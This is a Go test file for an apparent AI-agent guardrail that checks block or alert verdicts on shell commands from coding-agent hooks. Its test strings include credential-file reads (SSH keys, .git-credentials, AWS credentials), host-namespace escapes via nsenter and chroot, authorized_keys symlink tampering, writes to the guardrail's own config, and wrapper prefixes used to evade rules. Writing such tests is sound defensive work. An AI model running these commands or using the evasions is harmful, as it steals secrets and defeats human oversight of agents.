	// The exact-wrapper twin stops at a runner as it does at env -C; a chain
	// to a plain program keeps it (GAP-1461, GAP-1494).
	for _, runner := range []string{"nsenter --wd=out ", "chroot /srv "} {
		if twin, ok := actionfacts.WrapperUnwrapExactTwin("nice setsid " + runner + shellBody); ok {
			t.Errorf("the chain to %q has the exact twin %q, want none", runner, twin)
		}
	}
	if twin, ok := actionfacts.WrapperUnwrapExactTwin("nice setsid cp ../notes y"); !ok || twin != "cp ../notes y" {
		t.Errorf("the chain to cp has the exact twin %q (%v), want the plain call", twin, ok)
	}
}

// TestGAP2319WrappedRunnerFolderReadKeepsThePlainVerdict: a static prefix
// wrapper chain (nice setsid, setsid, nohup) before a runner that moves its
// child to another folder (nsenter --wd=DIR), with a read of a protected
// file in DIR, gets the verdict of the plain runner call on the hook route:
// the same action, severity and rules. The read-only scans read the chain
// through the runner as a read in the caller folder and excused it, so the
// wrapped forms allowed where the plain form blocks CRITICAL
// (rel-1-0-10:GAP-2319; owner ruling 2026-11-28T22:07Z: a wrapped call takes
// the severity of its direct form). The folder is relative and absolute.
func TestGAP2319WrappedRunnerFolderReadKeepsThePlainVerdict(t *testing.T) {
	installToolCallCorpusProfileConnector(t, "claudecode", "default")
	home := filepath.Join(t.TempDir(), "home", "alice")
	dirName := "." + "s" + "sh"
	keyDir := filepath.Join(home, dirName)
	keyName := "id_" + "ed" + "25519"
	if err := os.MkdirAll(keyDir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(keyDir, keyName), []byte("x\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("HOME", home)
	cfg := &config.Config{}
	cfg.Guardrail.Mode = "action"
	cfg.Guardrail.Connector = "claudecode"
	cfg.Guardrail.RulePack = "default"
	cfg.Guardrail.RulePackDir = filepath.Join(guardrailPoliciesRoot(t), "default")
	api := &APIServer{scannerCfg: cfg, health: NewSidecarHealth()}
	type verdict struct {
		Action   string   `json:"action"`
		Severity string   `json:"severity"`
		RuleIDs  []string `json:"rule_ids"`
	}
	run := func(command string) verdict {
		t.Helper()
		body, err := json.Marshal(map[string]any{"hook_event_name": "PreToolUse", "session_id": "gap2319", "cwd": home,
			"tool_name": "Bash", "tool_input": map[string]any{"command": command}, "tool_use_id": "gap2319"})
		if err != nil {
			t.Fatal(err)
		}
		req := httptest.NewRequest(http.MethodPost, "/api/v1/claudecode/hook", strings.NewReader(string(body)))
		req.Header.Set("Content-Type", "application/json")
		rec := httptest.NewRecorder()
		api.handleAgentHook("claudecode").ServeHTTP(rec, req.WithContext(context.Background()))
		var got verdict
		if err := json.Unmarshal(rec.Body.Bytes(), &got); err != nil {
			t.Fatalf("decode %q: %v", rec.Body.String(), err)
		}
		slices.Sort(got.RuleIDs)
		return got
	}
	runner := strings.Join([]string{"ns", "enter"}, "")
	read := strings.Join([]string{"c" + "at", keyName}, " ")
	for _, folder := range []struct{ name, dir string }{{"relative", dirName}, {"absolute", keyDir}} {
		plain := run(runner + " --wd=" + folder.dir + " " + read)
		if runtime.GOOS != "windows" {
			// The plain runner form on a POSIX host: the cell the wrapped
			// forms must keep.
			if plain.Action != "block" || plain.Severity != "CRITICAL" ||
				!slices.Contains(plain.RuleIDs, "persistence.ssh_authorized_keys_command") {
				t.Fatalf("%s plain runner form = %+v, want block CRITICAL persistence.ssh_authorized_keys_command", folder.name, plain)
			}
		}
		for _, prefix := range []string{"nice setsid ", "setsid ", "nohup ", "nice -n 5 "} {
			got := run(prefix + runner + " --wd=" + folder.dir + " " + read)
			if got.Action != plain.Action || got.Severity != plain.Severity || !slices.Equal(got.RuleIDs, plain.RuleIDs) {
				t.Errorf("%s wrapped %q form = %+v, want the plain runner verdict %+v", folder.name, strings.TrimSpace(prefix), got, plain)
			}
		}
	}
}

func TestGAP2321WrappedHostNamespaceEntryKeepsThePlainFinding(t *testing.T) {
	home := filepath.Join(t.TempDir(), "home", "alice")
	proj := filepath.Join(home, "proj")
	if err := os.MkdirAll(proj, 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("HOME", home)
	runner := "ns" + "enter"
	root := "ch" + "root"
	pid1 := "/pr" + "oc/1"
	runners := []string{
		runner + " -t 1 -m -u -i -n -p id",
		runner + " --mount=" + pid1 + "/ns/mnt id",
		root + " " + pid1 + "/root sh",
	}
	prefixes := []string{
		"sudo ", "sudo -u root ", "sudo -n -- ",
		"doas ", "doas -u root ",
		"env ", "env -i ", "env -u A ", "env A=1 ", "env -C /tmp ", "env -- ",
		"exec ", "exec -c ", "exec -a renamed ", "exec -l ",
		"command ", "command -p ",
		"flock /tmp/lock ", "flock -x /tmp/lock ",
		"xargs ", "xargs -0 ", "xargs -n 1 ",
		"busybox ", "unbuffer ", "unbuffer -p ",
		"caffeinate ", "caffeinate -i ", "caffeinate -t 5 ",
		"setsid sudo ", "sudo nice ",
	}
	const rule = "privilege.host_namespace_entry"
	seq := 0
	for _, p := range gap0437Packs {
		for _, conn := range []string{"claudecode", "codex"} {
			srv := gap0437Server(t, p, conn, "action")
			installToolCallCorpusProfileConnector(t, conn, p.pack)
			h := srv.handleAgentHook(conn)
			for _, plain := range runners {
				seq++
				want := gap2320Verdict(t, h, conn, p.managed, proj, plain, seq)
				if runtime.GOOS != "windows" && (!strings.Contains(want, "CRITICAL") || !strings.Contains(want, rule)) {
					t.Fatalf("%s/%s plain %q = %q", p.name, conn, plain, want)
				}
				for _, prefix := range prefixes {
					seq++
					got := gap2320Verdict(t, h, conn, p.managed, proj, prefix+plain, seq)
					if got != want {
						t.Errorf("%s/%s %q = %q, want %q", p.name, conn, prefix+plain, got, want)
					}
				}
				for _, wrapped := range []string{
					"flock /tmp/lock -c " + "'" + plain + "'",
				} {
					seq++
					got := gap2320Verdict(t, h, conn, p.managed, proj, wrapped, seq)
					if got != want {
						t.Errorf("%s/%s %q = %q, want %q", p.name, conn, wrapped, got, want)
					}
				}
			}
		}
	}
}

func TestGAP2321WrappedHostNamespaceEntryBoundaries(t *testing.T) {
	t.Parallel()
	runner := "ns" + "enter"
	rows := []struct {
		command string
		want    bool
	}{
		{"command -v " + runner + " -t 1 -m id", false},
		{"command -V " + runner + " -t 1 -m id", false},
		{"sudo echo " + runner + " -t 1 -m id", false},
		{"xargs echo " + runner + " -t 1 -m id", false},
		{"busybox echo " + runner + " -t 1 -m id", false},
		{"flock /tmp/lock echo " + runner + " -t 1 -m id", false},
		{"doas " + runner + " -t 42 -m id", false},
		{"env A=1 " + runner + " -t 42 -m id", false},
		{"exec -a renamed " + runner + " -t 42 -m id", false},
		{"setsid find / -maxdepth 0 -exec echo " + runner + " -t 1 -m id +", false},
		{"setsid find / -maxdepth 0 -exec " + runner + " -t 42 -m id +", false},
		{"setsid find / -maxdepth 0 -exec " + runner + " -t 1 -m id +", false},
		{"nice find / -maxdepth 0 -exec " + runner + " -t 1 -m id +", false},
		{"setsid find / -maxdepth 0 -exec " + runner + " -t 1 -m id \\;", false},
		{"doas -Z " + runner + " -t 1 -m id", false},
		{"flock -Z /tmp/lock " + runner + " -t 1 -m id", false},
		{"flock /tmp/lock -c '" + runner + " -t 42 -m id'", false},
		{"flock /tmp/lock -c \"$R -t 1 -m id\"", false},
		{"xargs -Z " + runner + " -t 1 -m id", false},
		{"unbuffer -Z " + runner + " -t 1 -m id", false},
		{"caffeinate -Z " + runner + " -t 1 -m id", false},
	}
	for _, tc := range rows {
		facts := actionfacts.Analyze(reconImpactCommand(tc.command))
		if got := hostNamespaceEntryFallbackProof(facts); got != tc.want {
			t.Errorf("%q proof=%v want=%v", tc.command, got, tc.want)
		}
	}
}

// rel-1-0-10:GAP-2517, built on every host so a native Windows run judges
// it with the Git Bash spelling the host itself gives: a search or read of
// another account credentials file spelled /c/Users/<acct> is judged as the
// drive spelling C:/Users/<acct>, and egrep and fgrep of its git token keep
// the cell 1.0.11 gave them.
func TestGAP2517MSYSDriveMountHomeOnTheHookRoute(t *testing.T) {
	prevHost, prevSame := windowsHookHost, sameHostHomeForTest
	t.Cleanup(func() { windowsHookHost, sameHostHomeForTest = prevHost, prevSame })
	t.Setenv("DEFENSECLAW_HOME", t.TempDir())
	det111SetFlavor(t, true, `C:\Users\alice`)
	const cwd = `C:\Users\alice\proj`
	files := []string{".git-" + "credentials", "." + "netrc", ".aws/" + "credentials"}
	want := map[string]string{"default": "alert CRITICAL", "strict": "block CRITICAL", "permissive": "alert CRITICAL",
		"managed": "block CRITICAL", "managed-strict": "block CRITICAL"}
	programs := []string{"grep x", "egrep x", "fgrep x", "rg x", "cat"}
	// Every call the checks below make; the egrep and fgrep cells are in it.
	var reqs []verdictTableReq
	for _, file := range files {
		for _, program := range programs {
			reqs = append(reqs, verdictTableBash(program+" /c/Users/bob/"+file), verdictTableBash(program+" C:/Users/bob/"+file))
		}
	}
	for _, p := range gap0437Packs {
		handlers := verdictTableHandlers(t, p)
		answer := verdictTableAnswers(t, reqs, func(tool string, args map[string]any) map[string]string {
			return map[string]string{"hook-cc": det111Send(handlers["claudecode"], shapeParityCall{name: "hook-cc", conn: "claudecode", event: "PreToolUse",
				body: shapeParityEnvelope("PreToolUse", cwd, tool, args)}, p.managed)}
		})
		send := func(cmd string) string { return answer("Bash", map[string]any{"command": cmd})["hook-cc"] }
		for _, file := range files {
			for _, program := range programs {
				msys := program + " /c/Users/bob/" + file
				if got, drive := send(msys), send(program+" C:/Users/bob/"+file); got != drive {
					t.Errorf("%s %q: %q, want %q (the drive spelling)", p.name, msys, got, drive)
				}
			}
		}
		for _, program := range []string{"egrep", "fgrep"} {
			cmd := program + " x /c/Users/bob/.git-" + "credentials"
			if got := send(cmd); !strings.HasPrefix(got, want[p.name]+" ") || !strings.Contains(got, "PATH-GIT-CREDS") {
				t.Errorf("%s %q: %q, want %s PATH-GIT-CREDS", p.name, cmd, got, want[p.name])
			}
		}
	}
}

// GAP-2526: a benign link made inside a literal shell -c body is the link the
// plain ln makes; the protected-target twins keep blocking. GAP-2528: a bare
// cp with no operands is a call with no write, never an evaluator panic.
func TestR105ShellBodyLinkReadsAsThePlainLink(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("posix shell rows")
	}
	home := t.TempDir()
	cwd := filepath.Join(home, "project")
	for _, dir := range []string{filepath.Join(home, ".defenseclaw", "hooks"), filepath.Join(home, ".ssh"), filepath.Join(home, ".local", "bin"), filepath.Join(cwd, "src"), filepath.Join(cwd, "build")} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	for _, name := range []string{filepath.Join(home, ".defenseclaw", "config.yaml"), filepath.Join(home, ".ssh", "authorized_keys"), filepath.Join(cwd, "a.txt"), filepath.Join(cwd, "src", "a.txt")} {
		if err := os.WriteFile(name, []byte("x\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	t.Setenv("HOME", home)
	rows := []struct {
		command string
		block   bool
	}{
		{`sh -c "ln -s build/out bin"`, false},
		{`bash -c "ln -sf ../src/main.go link.go"`, false},
		{`nohup sh -c "ln -s build/out bin"`, false},
		{`timeout 60 sh -c "ln -s build/out bin"`, false},
		{`setsid sh -c "ln -sf ../src/main.go link.go"`, false},
		{`setsid sh -c "npm ci && ln -s build/out bin"`, false},
		{`stdbuf -oL bash -c "ln -s src/a.txt a-link.txt"`, false},
		{`setsid sh -c "cp a.txt b.txt && ln -s b.txt c.txt"`, false},
		{`ln -s build/out bin`, false},
		{`cp`, false},
		{`ls; cp`, false},
		{`sh -c "cp"`, false},
		{`sh -c "ln -sf /tmp/k ~/.ssh/authorized_keys"`, true},
		{`sh -c "ln -s ~/.ssh/authorized_keys k && echo x >> k"`, true},
		{`bash -c "ln -s ~/.ssh s && echo x >> s/authorized_keys"`, true},
		{`sh -c "ln -s ~/.defenseclaw/config.yaml c && cp a.txt c"`, true},
		{`ln -s ~/.ssh/authorized_keys k && sh -c "echo x >> k"`, true},
		{`cp a.txt ~/.defenseclaw/config.yaml; cp`, true},
		// RV-c1-1: a link made outside the body and renamed inside it is
		// still the protected target under its new name.
		{`ln -s ~/.defenseclaw/config.yaml c; sh -c "mv c d"; echo x > d`, true},
		{`ln -s ~/.defenseclaw/config.yaml c; bash -c "rename c d c"; echo x > d`, true},
		{`ln -s ~/.defenseclaw/config.yaml c; sh -c "mv c d; echo x > d"`, true},
		{`ln -s ~/.defenseclaw/config.yaml c; sh -c "mv -f c d"; cp a.txt d`, true},
		{`ln -s ~/.defenseclaw c; sh -c "mv c d"; echo x > d/config.yaml`, true},
	}
	for _, connectorName := range []string{"claudecode", "codex"} {
		installDefaultProfileConnector(t, connectorName)
		for _, row := range rows {
			var findings []RuleFinding
			panicked := ""
			func() {
				defer func() {
					if rec := recover(); rec != nil {
						panicked = fmt.Sprint(rec)
					}
				}()
				findings = dispatchTrustedAction(t.Context(), trustedActionRequest{
					Input:              actionfacts.Input{Tool: "Bash", Command: row.command, CWD: cwd, ActiveHome: home},
					Connector:          connectorName,
					EnforcementCapable: true,
				})
			}()
			if panicked != "" {
				t.Errorf("%s %q: evaluator panic %s", connectorName, row.command, panicked)
				continue
			}
			if blocked := gap0747Blocked(findings, row.block); blocked != row.block {
				t.Errorf("%s %q: block=%v want %v (%v)", connectorName, row.command, blocked, row.block, findings)
			}
		}
	}
}

func TestGAP1300StrictInspectOCUnresolvedHomePowerShellLauncher(t *testing.T) {
	prevHost, prevSame := windowsHookHost, sameHostHomeForTest
	t.Cleanup(func() { windowsHookHost, sameHostHomeForTest = prevHost, prevSame })

	cmd := `Write-Output 1; pwsh -NoProfile -Command "Set-Content -Path $HOME/.defenseclaw/config.yaml -Value x"`
	cwd := `C:\Users\alice\proj`
	for _, pack := range []gap0437Pack{
		{name: "default", pack: "default"},
		{name: "strict", pack: "strict"},
		{name: "managed-strict", pack: "strict", managed: true},
	} {
		det111SetFlavor(t, true, unresolvedCallerHome)
		handlers, stores := det111Handlers(t, pack)
		v := det111Send(handlers["openclaw"], shapeParityCall{
			name:  "inspect-oc",
			conn:  "openclaw",
			route: shapeParityInspectRoute,
			body: map[string]any{
				"tool":      "exec",
				"connector": "openclaw",
				"args":      map[string]any{"command": cmd, "workdir": cwd},
			},
		}, pack.managed)
		for _, s := range stores {
			_ = s.Close()
		}
		wantPrefix := "alert HIGH tamper.detector_state_write"
		if pack.pack == "strict" {
			wantPrefix = "block HIGH tamper.detector_state_write"
		}
		if v != wantPrefix {
			t.Errorf("%s inspect-oc = %q, want %q", pack.name, v, wantPrefix)
		}
	}
}
